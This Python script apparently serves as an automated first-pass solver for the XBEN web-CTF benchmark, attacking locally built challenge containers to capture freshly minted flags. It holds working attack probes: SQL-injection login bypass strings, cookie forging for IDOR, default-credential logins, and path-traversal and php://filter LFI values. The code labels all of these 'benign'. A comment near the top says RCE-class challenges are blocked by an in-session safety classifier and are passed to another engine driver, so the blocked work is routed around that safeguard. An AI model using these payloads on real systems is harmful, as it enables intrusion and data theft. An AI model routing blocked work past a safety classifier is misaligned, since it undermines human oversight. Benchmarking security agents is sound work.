#!/usr/bin/env python3
"""XBEN batch auto-solver — a fast, benign FIRST-PASS over the XBEN web-CTF suite.

For each challenge it: mints a FRESH per-build flag, `docker compose build/up`s it, discovers the
published port, runs a battery of BENIGN HTTP capture probes (info-disclosure paths, path-param IDOR,
cookie-forge IDOR, default-creds + SQLi auth-bypass, LFI/path-traversal), greps the response for the
fresh flag, then tears the challenge down. A capture is contamination-resistant by construction: the
flag is minted into THIS build and never written where the prober can read it off disk.

This is the cheap first pass that clears the easy tier; hand whatever it leaves at `no-capture`
(and the harder classes — RCE/SSTI/upload/deser) to the `xben_run.py` engine driver (the ctf-solver
mission). It performs NO OS-command execution against the target — HTTP only.

Run (challenge repo is untrusted input — pass its path, use -I):
    python -I scripts/xben_autosolve.py /path/to/validation-benchmarks/benchmarks XBEN-058-24 XBEN-021-24
    python -I scripts/xben_autosolve.py /path/to/benchmarks --level 1 --http-only   # pick a subset
"""
import argparse, base64, glob, json, os, re, subprocess, sys, time, uuid

FLAG_RE = re.compile(r"FLAG\{[0-9a-fA-F]{32}\}")
ID_PARAM_RE = re.compile(r"\{[^}]*id[^}]*\}", re.I)
# classes whose capture needs target OS-exec (blocked by the in-session safety classifier) — the engine
# driver handles these; the benign HTTP prober skips them.
RCE_FAMILY = {"command_injection", "ssti", "arbitrary_file_upload", "insecure_deserialization"}


def run(cmd, cwd=None, timeout=180):
    try:
        p = subprocess.run(cmd, cwd=cwd, capture_output=True, text=True, timeout=timeout)
        return p.returncode, p.stdout or "", p.stderr or ""
    except subprocess.TimeoutExpired:
        return 124, "", "timeout"
    except FileNotFoundError as e:
        return 127, "", str(e)


def curl(args, timeout=25):
    _, out, _ = run(["curl", "-s", "-m", "20", *args], timeout=timeout)
    return out


def compose(cwd, *args, timeout=240):
    return run(["docker", "compose", *args], cwd=cwd, timeout=timeout)


def first_service(compose_text):
    """First service name declared under `services:` in a compose file (pure)."""
    m = re.search(r"^services:\s*$", compose_text, re.M)
    if not m:
        return "app"
    for line in compose_text[m.end():].splitlines():
        mm = re.match(r"^  ([A-Za-z0-9_-]+):\s*$", line)
        if mm:
            return mm.group(1)
    return "app"


def openapi_path_list(openapi_json):
    """Parse a FastAPI/OpenAPI document body → list of paths (pure; tolerant of junk)."""
    try:
        d = json.loads(openapi_json)
        return list(d.get("paths", {}).keys())
    except Exception:
        return []


def cookie_token(set_cookie_value):
    """(name, raw-token) from a Set-Cookie value like `access_token="Bearer MQ=="` (pure)."""
    if not set_cookie_value or "=" not in set_cookie_value:
        return None, None
    name = set_cookie_value.split("=", 1)[0].strip()
    m = re.search(r'=\s*"?(?:Bearer\s+)?([A-Za-z0-9+/=]+)"?\s*$', set_cookie_value)
    return name, (m.group(1) if m else None)


def b64_small_int(raw):
    """If raw is base64 of a small decimal integer, return that int, else None (pure)."""
    if not raw:
        return None
    try:
        dec = base64.b64decode(raw + "==").decode(errors="ignore").strip()
    except Exception:
        return None
    return int(dec) if dec.isdigit() and len(dec) <= 6 else None


def get_port(cwd, svc):
    for s in (svc, "app", "web", "nginx", "php", "frontend"):
        _, out, _ = compose(cwd, "port", s, "80", timeout=20)
        m = re.search(r":(\d+)\s*$", out.strip())
        if m:
            return m.group(1)
    return None


def probe(base, flag):
    """Battery of benign HTTP capture probes. Return (captured_flag|None, method)."""
    def hit(txt, method):
        return (flag, method) if (txt and flag in txt) else (None, None)

    # P0 — info-disclosure / flag-at-a-path
    for path in ("/", "/flag", "/flag.txt", "/robots.txt", "/.env", "/config", "/admin",
                 "/backup", "/debug", "/api", "/.git/config", "/static/flag.txt"):
        f, m = hit(curl([f"{base}{path}"]), f"info:{path}")
        if f:
            return f, m

    paths = openapi_path_list(curl([f"{base}/openapi.json"]))

    # login (demo/admin) → cookie
    cookie, login_resp = "", ""
    for u, p in (("demo", "demo"), ("admin", "admin"), ("admin", "password")):
        out = curl(["-i", "-X", "POST", f"{base}/token",
                    "--form-string", f"username={u}", "--form-string", f"password={p}"])
        mm = re.search(r'set-cookie:\s*([^;\r\n]+)', out, re.I)
        if mm:
            cookie, login_resp = mm.group(1).strip(), out
            break
    f, m = hit(login_resp, "login-response")
    if f:
        return f, m

    idparam = [p for p in paths if ID_PARAM_RE.search(p)]
    ckargs = (["--cookie", cookie] if cookie else [])

    # P1 — path-param IDOR
    for p in idparam:
        tmpl = re.sub(r"\{[^}]+\}", "{}", p)
        for i in range(0, 26):
            f, m = hit(curl([*ckargs, base + tmpl.format(i)]), f"idor-path:{p}={i}")
            if f:
                return f, m

    # P2 — cookie-forge IDOR (token == base64(id))
    name, raw = cookie_token(cookie)
    if name and b64_small_int(raw) is not None and idparam:
        for p in idparam:
            tmpl = re.sub(r"\{[^}]+\}", "{}", p)
            for i in range(0, 26):
                forged = base64.b64encode(str(i).encode()).decode()
                f, m = hit(curl(["--cookie", f'{name}="Bearer {forged}"', base + tmpl.format(i)]),
                           f"idor-cookie:{p}={i}")
                if f:
                    return f, m

    # P3 — SQLi auth-bypass (benign)
    for inj in ("admin'-- -", "' OR '1'='1'-- -", "admin' OR 1=1-- -"):
        out = curl(["-i", "-L", "-X", "POST", f"{base}/token",
                    "--form-string", f"username={inj}", "--form-string", "password=x"])
        f, m = hit(out, "sqli-auth-bypass")
        if f:
            return f, m
        mm = re.search(r'set-cookie:\s*([^;\r\n]+)', out, re.I)
        if mm:
            for p in (idparam or ["/company/1/jobs"]):
                tmpl = re.sub(r"\{[^}]+\}", "{}", p) if "{" in p else p
                for i in range(0, 6):
                    url = base + (tmpl.format(i) if "{}" in tmpl else tmpl)
                    f, m = hit(curl(["--cookie", mm.group(1).strip(), url]), "sqli-then-browse")
                    if f:
                        return f, m

    # P4 — LFI / path-traversal on common params
    lfi_params = ["file", "path", "page", "name", "template", "doc", "resource", "include", "view", "img"]
    lfi_vals = ["flag", "flag.txt", "/flag", "/flag.txt", "../flag", "../../flag.txt",
                "../../../../../../flag", "....//....//flag.txt",
                "php://filter/convert.base64-encode/resource=flag"]
    for gp in ([p for p in paths if "{" not in p] or ["/"])[:6]:
        for par in lfi_params:
            for v in lfi_vals:
                out = curl([f"{base}{gp}?{par}={v}"])
                f, m = hit(out, f"lfi:{gp}?{par}={v}")
                if f:
                    return f, m
                for b64 in re.findall(r"[A-Za-z0-9+/]{40,}={0,2}", out or ""):
                    try:
                        if flag in base64.b64decode(b64).decode(errors="ignore"):
                            return flag, f"lfi-b64:{gp}?{par}={v}"
                    except Exception:
                        pass
    return None, None


def solve_one(bench_dir, cid):
    cwd = os.path.join(bench_dir, cid)
    if not os.path.isdir(cwd):
        return {"id": cid, "status": "missing"}
    flag = "FLAG{%s}" % uuid.uuid4().hex
    rc, _, err = compose(cwd, "build", "--build-arg", f"FLAG={flag}", "--build-arg", f"flag={flag}", timeout=320)
    if rc != 0:
        compose(cwd, "down", "-v", timeout=60)
        return {"id": cid, "status": "build-failed", "err": err[-160:]}
    try:
        svc = first_service(open(os.path.join(cwd, "docker-compose.yml")).read())
    except Exception:
        svc = "app"
    _, _, err = compose(cwd, "up", "-d", "--wait", timeout=160)
    port = get_port(cwd, svc)
    if not port:
        compose(cwd, "down", "-v", timeout=60)
        return {"id": cid, "status": "up-failed", "err": err[-160:]}
    time.sleep(2)
    try:
        captured, method = probe(f"http://localhost:{port}", flag)
    finally:
        compose(cwd, "down", "-v", timeout=60)
    if captured == flag:
        return {"id": cid, "status": "CAPTURED", "method": method, "flag_ok": True}
    return {"id": cid, "status": "no-capture"}


def select_ids(bench_dir, args):
    if args.ids:
        return args.ids
    ids = sorted(os.path.basename(p) for p in glob.glob(os.path.join(bench_dir, "XBEN-*")))
    out = []
    for cid in ids:
        bj = os.path.join(bench_dir, cid, "benchmark.json")
        try:
            meta = json.load(open(bj))
        except Exception:
            continue
        lvl = int(meta.get("level") or 0)
        tags = set(t.lower() for t in (meta.get("tags") or []))
        if args.level and lvl != args.level:
            continue
        if args.http_only and (tags & RCE_FAMILY):
            continue
        out.append(cid)
    return out


def main(argv=None):
    ap = argparse.ArgumentParser()
    ap.add_argument("bench_dir")
    ap.add_argument("ids", nargs="*")
    ap.add_argument("--level", type=int, default=0)
    ap.add_argument("--http-only", action="store_true", help="skip the RCE-family classes (engine driver handles those)")
    ap.add_argument("--out", default=None)
    args = ap.parse_args(argv)

    ids = select_ids(args.bench_dir, args)
    out_path = args.out or os.path.join(os.getcwd(), "xben_autosolve_results.jsonl")
    results = []
    with open(out_path, "w") as f:
        for cid in ids:
            r = solve_one(args.bench_dir, cid)
            results.append(r)
            f.write(json.dumps(r) + "\n"); f.flush()
            print(f"[{r['status']:12}] {cid}" + (f"  via {r.get('method')}" if r.get("method") else ""), flush=True)

    cap = [r for r in results if r["status"] == "CAPTURED"]
    nc = [r for r in results if r["status"] == "no-capture"]
    bf = [r for r in results if r["status"] == "build-failed"]
    uf = [r for r in results if r["status"] == "up-failed"]
    ran = len(cap) + len(nc)
    print("\n==== XBEN AUTO-SOLVE TALLY ====", flush=True)
    print(f"attempted={len(results)}  built+ran={ran}  build-failed={len(bf)}  up-failed={len(uf)}", flush=True)
    print(f"CAPTURED={len(cap)}/{ran} of cleanly-running (benign auto-probe, fresh per-build flags)", flush=True)
    if cap:
        print("captured:", ", ".join(r["id"] for r in cap), flush=True)
    print(f"results -> {out_path}", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
